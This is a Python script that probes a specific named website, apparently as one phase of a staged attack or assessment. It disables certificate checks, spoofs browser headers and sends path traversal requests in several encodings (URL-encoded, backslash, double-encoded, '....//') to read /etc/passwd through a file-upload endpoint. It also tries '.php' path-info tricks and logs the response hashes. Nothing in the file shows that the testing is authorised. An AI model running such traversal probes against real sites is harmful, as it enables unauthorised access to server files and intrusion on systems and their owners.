import hashlib, http.client, json, ssl, time
BASE="txzxkf.com"; V1="wvnj5nfobf3u6j2"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
def req(path,visitor=V1):
    h={"Accept":"*/*","User-Agent":UA,"Origin":"https://txzxkf.com","Referer":"https://txzxkf.com/chat/"}
    if visitor: h.update({"x-rcs-visitor":visitor,"x-rcs-client":"web","x-rcs-gate":"","x-rcs-epoch":"50"})
    c=http.client.HTTPSConnection(BASE,443,timeout=25,context=CTX); c.request("GET",path,headers=h)
    r=c.getresponse(); raw=r.read(); st=r.status; ct=r.getheader("Content-Type"); cd=r.getheader("Content-Disposition"); c.close(); time.sleep(0.7)
    return st, raw, ct, cd
out=[]
def rec(tag,path,visitor=V1):
    st,raw,ct,cd=req(path,visitor)
    h=hashlib.md5(raw).hexdigest(); item={"tag":tag,"path":path,"status":st,"len":len(raw),"md5":h,"ct":ct,"cd":cd,"snip":raw[:80].decode("utf-8","replace").replace("\n"," ")}
    out.append(item); print(json.dumps(item,ensure_ascii=False)[:330]); return item
# index baseline
idx=rec("index_baseline","/")
# traversal response md5 compare
trav=rec("file_trav_enc1","/api/files/rcs_uploads/9orxnuquh9klv5q/..%2f..%2f..%2f..%2fetc%2fpasswd")
print("TRAV_EQ_INDEX:", trav["md5"]==idx["md5"])
# more encodings (stop after few)
rec("file_trav_bs","/api/files/rcs_uploads/9orxnuquh9klv5q/..%5c..%5c..%5c..%5cetc%5cpasswd")
rec("file_trav_dbl","/api/files/rcs_uploads/9orxnuquh9klv5q/%252e%252e%252f%252e%252e%252fetc%252fpasswd")
rec("file_trav_dotslash","/api/files/rcs_uploads/9orxnuquh9klv5q/....//....//etc/passwd")
rec("file_trav_one","/api/files/rcs_uploads/9orxnuquh9klv5q/..%2f9orxnuquh9klv5q%2fp6_104928_zub7htu71f.png")
# Q09 nginx path-info style probes (no execution expected: Go backend)
rec("pathinfo_png","/api/files/rcs_uploads/9orxnuquh9klv5q/p6_104928_zub7htu71f.png/.php")
rec("index_php","/index.php")
rec("api_index_php","/api/index.php")
json.dump(out,open("/tmp/phase8_misc.json","w",encoding="utf-8"),ensure_ascii=False,indent=1)
